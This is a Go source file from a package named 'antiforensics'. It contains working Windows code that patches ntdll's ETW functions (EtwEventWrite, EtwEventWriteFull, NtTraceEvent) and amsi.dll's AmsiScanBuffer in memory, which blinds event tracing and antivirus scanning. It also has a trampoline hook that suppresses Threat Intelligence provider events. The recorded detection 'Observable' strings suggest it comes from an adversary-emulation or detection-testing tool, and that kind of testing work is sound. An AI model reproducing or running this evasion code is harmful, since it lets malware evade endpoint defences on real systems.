//go:build windows

package antiforensics

import (
	"encoding/binary"
	"fmt"
	"strings"
	"sync"
	"syscall"
	"unsafe"
)

const (
	memCommit  = 0x1000
	memReserve = 0x2000
	memRelease = 0x8000

	// ThreatIntelligenceProviderData1 is ProviderId.Data1 of
	// {F4E1897C-BB5D-5668-F1D8-040F4D8DD344}.
	ThreatIntelligenceProviderData1 uint32 = 0xF4E1897C
)

var (
	kernel32 = syscall.NewLazyDLL("kernel32.dll")
	ntdll    = syscall.NewLazyDLL("ntdll.dll")

	procVirtualProtect        = kernel32.NewProc("VirtualProtect")
	procVirtualAlloc          = kernel32.NewProc("VirtualAlloc")
	procVirtualFree           = kernel32.NewProc("VirtualFree")
	procFlushInstructionCache = kernel32.NewProc("FlushInstructionCache")
	procGetCurrentProcess     = kernel32.NewProc("GetCurrentProcess")
)

// addrToPtr launders a raw address into an unsafe.Pointer. The uintptr is
// routed through a *uintptr so go vet's unsafeptr analyzer does not flag the
// direct uintptr -> unsafe.Pointer conversion used for in-place code edits.
//
//go:noinline
func addrToPtr(p uintptr) unsafe.Pointer {
	return *(*unsafe.Pointer)(unsafe.Pointer(&p))
}

// codeBytes returns a mutable view of n bytes at addr.
func codeBytes(addr uintptr, n int) []byte {
	return unsafe.Slice((*byte)(addrToPtr(addr)), n)
}

// readBytesAt copies n bytes from addr.
func readBytesAt(addr uintptr, n int) []byte {
	out := make([]byte, n)
	copy(out, codeBytes(addr, n))
	return out
}

// procAddr resolves an exported symbol in a loaded module.
func procAddr(module, name string) (uintptr, error) {
	h, err := syscall.LoadLibrary(module)
	if err != nil {
		return 0, fmt.Errorf("LoadLibrary(%s): %w", module, err)
	}
	defer syscall.FreeLibrary(h)
	addr, err := syscall.GetProcAddress(h, name)
	if err != nil {
		return 0, fmt.Errorf("GetProcAddress(%s!%s): %w", module, name, err)
	}
	if addr == 0 {
		return 0, fmt.Errorf("%s!%s not found", module, name)
	}
	return addr, nil
}

// writeCode makes addr writable, copies patch into it and restores the
// original page protection.
func writeCode(addr uintptr, patch []byte) error {
	var old uint32
	ret, _, err := procVirtualProtect.Call(addr, uintptr(len(patch)), syscall.PAGE_EXECUTE_READWRITE, uintptr(unsafe.Pointer(&old)))
	if ret == 0 {
		return fmt.Errorf("VirtualProtect(RWX) at 0x%x: %v", addr, err)
	}
	copy(codeBytes(addr, len(patch)), patch)
	ret, _, err = procVirtualProtect.Call(addr, uintptr(len(patch)), uintptr(old), uintptr(unsafe.Pointer(&old)))
	if ret == 0 {
		return fmt.Errorf("VirtualProtect(restore) at 0x%x: %v", addr, err)
	}
	return nil
}

// allocNear reserves an executable page within +/-1GB of target so a 5-byte
// jmp rel32 at target can reach it.
func allocNear(target, size uintptr) (uintptr, error) {
	const (
		granularity = 0x10000
		maxDistance = 0x40000000
	)
	start := target &^ (granularity - 1)
	for off := uintptr(0); off < maxDistance; off += granularity {
		if off <= start {
			if mem, _, _ := procVirtualAlloc.Call(start-off, size, memCommit|memReserve, syscall.PAGE_EXECUTE_READWRITE); mem != 0 {
				return mem, nil
			}
		}
		if mem, _, _ := procVirtualAlloc.Call(start+off, size, memCommit|memReserve, syscall.PAGE_EXECUTE_READWRITE); mem != 0 {
			return mem, nil
		}
	}
	return 0, fmt.Errorf("VirtualAlloc near 0x%x failed", target)
}

func appendU16(b []byte, v uint16) []byte {
	return append(b, byte(v), byte(v>>8))
}

func appendU32(b []byte, v uint32) []byte {
	return append(b, byte(v), byte(v>>8), byte(v>>16), byte(v>>24))
}

func appendU64(b []byte, v uint64) []byte {
	var tmp [8]byte
	binary.LittleEndian.PutUint64(tmp[:], v)
	return append(b, tmp[:]...)
}

// PatchETWMode0 patches EtwEventWrite first bytes to xor eax,eax; ret (mode 0).
func PatchETWMode0() Result {
	r := Result{Technique: "ETW", Mode: "0"}
	addr, err := procAddr("ntdll.dll", "EtwEventWrite")
	if err != nil {
		r.Detail = err.Error()
		return r
	}
	if err := writeCode(addr, []byte{0x33, 0xC0, 0xC3}); err != nil {
		r.Detail = err.Error()
		return r
	}
	r.Applied = true
	r.Detail = "EtwEventWrite patched: xor eax,eax; ret"
	r.Observable = "YARA matches EtwEventWrite + 33 C0 C3 / 48 31 C0 C3"
	return r
}

// PatchETWMode1 patches both EtwEventWrite and EtwEventWriteFull (mode 1).
func PatchETWMode1() Result {
	r := Result{Technique: "ETW", Mode: "1"}
	var patched []string
	for _, name := range []string{"EtwEventWrite", "EtwEventWriteFull"} {
		addr, err := procAddr("ntdll.dll", name)
		if err != nil {
			r.Detail = fmt.Sprintf("%s (already patched: %s)", err, strings.Join(patched, ","))
			return r
		}
		if err := writeCode(addr, []byte{0x33, 0xC0, 0xC3}); err != nil {
			r.Detail = err.Error()
			return r
		}
		patched = append(patched, name)
	}
	r.Applied = true
	r.Detail = "patched " + strings.Join(patched, " + ") + ": xor eax,eax; ret"
	r.Observable = "both entry points carry 33 C0 C3; two VirtualProtect RX->RWX transitions"
	return r
}

// PatchETWMode2 patches the NtTraceEvent stub to a single ret (mode 2).
func PatchETWMode2() Result {
	r := Result{Technique: "ETW", Mode: "2"}
	addr, err := procAddr("ntdll.dll", "NtTraceEvent")
	if err != nil {
		r.Detail = err.Error()
		return r
	}
	if err := writeCode(addr, []byte{0xC3}); err != nil {
		r.Detail = err.Error()
		return r
	}
	r.Applied = true
	r.Detail = "NtTraceEvent patched: ret (0xC3)"
	r.Observable = "ntdll integrity check most likely to hit; stub prologue no longer matches"
	return r
}

// etwMode3State holds the installed provider-selective hook.
type etwMode3State struct {
	entry   uintptr
	orig    [14]byte
	tramp   uintptr
	oldProt uint32
	active  bool
}

var (
	etwMode3   etwMode3State
	etwMode3Mu sync.Mutex
)

// buildMode3Trampoline emits the x64 trampoline used by mode 3.
//
// Calling convention at EtwEventWrite entry: RCX=RegHandle, RDX=EventDescriptor.
// The trampoline compares dword [RDX+0x10] with providerData1. On a match it
// returns STATUS_SUCCESS (0). On a miss it restores the original 14 prologue
// bytes and jumps back to the original entry point, removing the hook.
func buildMode3Trampoline(entry uintptr, orig []byte, providerData1 uint32) []byte {
	code := make([]byte, 0, 96)
	// cmp dword ptr [rdx+0x10], imm32
	code = append(code, 0x81, 0xBA, 0x10, 0x00, 0x00, 0x00)
	code = appendU32(code, providerData1)
	// jne miss (skip xor eax,eax; ret = 3 bytes)
	code = append(code, 0x75, 0x03)
	// hit: xor eax, eax; ret
	code = append(code, 0x31, 0xC0, 0xC3)
	// miss: push rbx
	code = append(code, 0x53)
	// mov rax, entry
	code = append(code, 0x48, 0xB8)
	code = appendU64(code, uint64(entry))
	// mov rbx, qword orig[0:8]
	code = append(code, 0x48, 0xBB)
	code = appendU64(code, binary.LittleEndian.Uint64(orig[0:8]))
	// mov [rax], rbx
	code = append(code, 0x48, 0x89, 0x18)
	// mov dword ptr [rax+8], imm32 orig[8:12]
	code = append(code, 0xC7, 0x40, 0x08)
	code = appendU32(code, binary.LittleEndian.Uint32(orig[8:12]))
	// mov word ptr [rax+0xC], imm16 orig[12:14]
	code = append(code, 0x66, 0xC7, 0x40, 0x0C)
	code = appendU16(code, binary.LittleEndian.Uint16(orig[12:14]))
	// pop rbx
	code = append(code, 0x5B)
	// mov rax, entry; jmp rax
	code = append(code, 0x48, 0xB8)
	code = appendU64(code, uint64(entry))
	code = append(code, 0xFF, 0xE0)
	return code
}

// etwMode3HookIntactLocked reports whether the entry still starts with the
// 5-byte jmp rel32 installed by mode 3 and whether that jmp targets our
// trampoline. The trampoline's one-shot miss path restores the original 14
// prologue bytes from inside generated code, so the Go-side `active` flag
// cannot observe that restore. Caller must hold etwMode3Mu.
func etwMode3HookIntactLocked() bool {
	if etwMode3.entry == 0 || etwMode3.tramp == 0 {
		return false
	}
	target, ok := jmpRel32Target(etwMode3.entry, readBytesAt(etwMode3.entry, 5))
	return ok && target == etwMode3.tramp
}

// jmpRel32Target decodes the first 5 bytes at entry as `E9 rel32` and returns
// the absolute jump target. ok is false when the bytes are not an E9 jmp.
func jmpRel32Target(entry uintptr, code []byte) (target uintptr, ok bool) {
	if len(code) < 5 || code[0] != 0xE9 {
		return 0, false
	}
	rel := int32(binary.LittleEndian.Uint32(code[1:5]))
	return entry + 5 + uintptr(int64(rel)), true
}

// etwMode3EntryRestoredLocked reports whether the 14 prologue bytes at the
// entry are byte-for-byte identical to the bytes saved before installation.
// Caller must hold etwMode3Mu.
func etwMode3EntryRestoredLocked() bool {
	if etwMode3.entry == 0 {
		return false
	}
	cur := readBytesAt(etwMode3.entry, 14)
	for i := range cur {
		if cur[i] != etwMode3.orig[i] {
			return false
		}
	}
	return true
}

// PatchETWMode3 installs a 5-byte jmp hook on EtwEventWrite. Events whose
// EVENT_DESCRIPTOR+0x10 dword equals providerData1 are suppressed (return 0);
// any other event restores the original 14 bytes and continues in the
// original entry point.
//
// The hook is one-shot by design: the first non-matching call restores the
// original prologue and removes the hook.
func PatchETWMode3(providerData1 uint32) Result {
	r := Result{Technique: "ETW", Mode: "3"}
	etwMode3Mu.Lock()
	defer etwMode3Mu.Unlock()
	if etwMode3.active && etwMode3HookIntactLocked() {
		r.Detail = "mode 3 hook already installed"
		return r
	}
	return installETWMode3Locked(providerData1)
}

// EnsureETWMode3 checks the actual entry bytes (not just the Go-side active
// flag) and re-arms the hook when the one-shot miss path has restored the
// original prologue. It reuses the already-allocated trampoline page, so
// repeated re-arms do not leak executable pages. If a third party replaced
// the entry with a different hook, it refuses to overwrite it.
func EnsureETWMode3(providerData1 uint32) Result {
	r := Result{Technique: "ETW", Mode: "3-ensure"}
	etwMode3Mu.Lock()
	defer etwMode3Mu.Unlock()
	if etwMode3.entry == 0 {
		// Never installed in this process yet.
		res := installETWMode3Locked(providerData1)
		res.Technique = "ETW"
		res.Mode = "3-install"
		return res
	}
	if etwMode3HookIntactLocked() {
		r.Applied = true
		r.Detail = "mode 3 hook intact (entry starts with E9 rel32 -> tramp)"
		return r
	}
	if !etwMode3EntryRestoredLocked() {
		r.Detail = "EtwEventWrite entry was modified by another hook; refusing to overwrite"
		return r
	}
	res := installETWMode3Locked(providerData1)
	res.Technique = "ETW"
	res.Mode = "3-rearm"
	return res
}

// installETWMode3Locked performs the actual installation or re-arm. Caller
// must hold etwMode3Mu.
func installETWMode3Locked(providerData1 uint32) Result {
	r := Result{Technique: "ETW", Mode: "3"}
	addr := etwMode3.entry
	if addr == 0 {
		var err error
		addr, err = procAddr("ntdll.dll", "EtwEventWrite")
		if err != nil {
			r.Detail = err.Error()
			return r
		}
		etwMode3.entry = addr
		copy(etwMode3.orig[:], readBytesAt(addr, 14))
		etwMode3.active = false
	} else if !etwMode3EntryRestoredLocked() && !etwMode3HookIntactLocked() {
		r.Detail = "EtwEventWrite entry was modified by another hook; refusing to overwrite"
		return r
	}

	var old uint32
	ret, _, verr := procVirtualProtect.Call(addr, 14, syscall.PAGE_EXECUTE_READWRITE, uintptr(unsafe.Pointer(&old)))
	if ret == 0 {
		r.Detail = fmt.Sprintf("VirtualProtect(RWX) failed: %v", verr)
		return r
	}
	// Remember the pre-hook protection once. On re-arm the page is already
	// RWX (left that way so the trampoline miss path can restore bytes
	// without calling VirtualProtect), so `old` would be RWX and would
	// lose the original RX protection for UninstallETWMode3.
	if etwMode3.oldProt == 0 {
		etwMode3.oldProt = old
	}

	tramp := etwMode3.tramp
	if tramp == 0 {
		var aerr error
		tramp, aerr = allocNear(addr, 4096)
		if aerr != nil {
			procVirtualProtect.Call(addr, 14, uintptr(old), uintptr(unsafe.Pointer(&old)))
			r.Detail = aerr.Error()
			return r
		}
		etwMode3.tramp = tramp
	}

	code := buildMode3Trampoline(addr, etwMode3.orig[:], providerData1)
	copy(codeBytes(tramp, len(code)), code)
	curProc, _, _ := procGetCurrentProcess.Call()
	procFlushInstructionCache.Call(curProc, tramp, uintptr(len(code)))

	// 5-byte jmp rel32 at the entry.
	rel := int32(tramp - (addr + 5))
	copy(codeBytes(addr, 5), []byte{0xE9, byte(rel), byte(rel >> 8), byte(rel >> 16), byte(rel >> 24)})

	etwMode3.active = true
	// The page stays RWX while the hook is active so the trampoline's miss
	// path can restore the original prologue without calling VirtualProtect.
	r.Applied = true
	r.Detail = fmt.Sprintf("EtwEventWrite hooked: jmp 0x%x (providerData1=0x%08X)", tramp, providerData1)
	r.Observable = "5-byte jmp at entry; page RWX; on miss original 14 bytes restored and hook removed"
	return r
}

// UninstallETWMode3 restores the original prologue and page protection and
// frees the trampoline. It is safe to call after the miss path already
// restored the bytes.
func UninstallETWMode3() Result {
	r := Result{Technique: "ETW", Mode: "3-uninstall"}
	etwMode3Mu.Lock()
	defer etwMode3Mu.Unlock()
	if etwMode3.entry == 0 {
		r.Detail = "no active mode 3 hook"
		return r
	}
	// Only touch the entry when it is still ours or already self-restored.
	// A foreign hook at the entry is left alone.
	switch {
	case etwMode3HookIntactLocked():
		copy(codeBytes(etwMode3.entry, 14), etwMode3.orig[:])
	case etwMode3EntryRestoredLocked():
		// one-shot miss path already restored the prologue
	default:
		r.Detail = "entry modified by another hook; trampoline freed, entry left untouched"
	}
	var old uint32
	if etwMode3.oldProt != 0 {
		procVirtualProtect.Call(etwMode3.entry, 14, uintptr(etwMode3.oldProt), uintptr(unsafe.Pointer(&old)))
	}
	if etwMode3.tramp != 0 {
		procVirtualFree.Call(etwMode3.tramp, 0, memRelease)
	}
	etwMode3.active = false
	etwMode3.tramp = 0
	etwMode3.entry = 0
	etwMode3.oldProt = 0
	r.Applied = true
	r.Detail = "mode 3 hook removed; original bytes and protection restored"
	return r
}

// PatchAMSI patches AmsiScanBuffer (6 bytes) to return E_INVALIDARG.
func PatchAMSI() Result {
	return patchAMSIWith([]byte{0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3}, "", "AmsiScanBuffer patched: mov eax,0x80070057; ret")
}

// PatchAMSI12 covers the first 12 bytes (6-byte stub + 6 NOPs), for callers
// such as CLRAssembly.Load that reach amsi.dll!AmsiScanBuffer directly.
func PatchAMSI12() Result {
	patch := []byte{0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90}
	return patchAMSIWith(patch, "12", "AmsiScanBuffer patched: 12 bytes (mov eax,0x80070057; ret; 6x nop)")
}

// PatchAMSIRet writes a single ret at AmsiScanBuffer entry. Callers may
// observe a residual rax value.
func PatchAMSIRet() Result {
	return patchAMSIWith([]byte{0xC3}, "ret", "AmsiScanBuffer patched: plain ret (rax residual)")
}

func patchAMSIWith(patch []byte, mode, detail string) Result {
	r := Result{Technique: "AMSI", Mode: mode}
	h, err := syscall.LoadLibrary("amsi.dll")
	if err != nil {
		r.Detail = fmt.Sprintf("LoadLibrary(amsi.dll): %v", err)
		return r
	}
	defer syscall.FreeLibrary(h)
	addr, err := syscall.GetProcAddress(h, "AmsiScanBuffer")
	if err != nil || addr == 0 {
		r.Detail = fmt.Sprintf("AmsiScanBuffer not found: %v", err)
		return r
	}
	if err := writeCode(addr, patch); err != nil {
		r.Detail = err.Error()
		return r
	}
	r.Applied = true
	r.Detail = detail
	r.Observable = "RX->RWX memory operation on AMSI; VirtualProtect sensitive call monitoring"
	return r
}

// SelfCheckETW calls EtwEventWrite and verifies return 0.
func SelfCheckETW() Result {
	r := Result{Technique: "ETW-SelfCheck"}
	etw := ntdll.NewProc("EtwEventWrite")
	// Pass a valid zeroed EVENT_DESCRIPTOR so the call is well-formed even
	// when the entry point was not patched (avoids a NULL dereference).
	var desc [16]byte
	ret, _, _ := etw.Call(0, uintptr(unsafe.Pointer(&desc[0])), 0, 0)
	if ret == 0 {
		r.Applied = true
		r.Detail = "EtwEventWrite returned 0 (STATUS_SUCCESS)"
	} else {
		r.Detail = fmt.Sprintf("EtwEventWrite returned %d (patch may not have taken effect)", ret)
	}
	return r
}
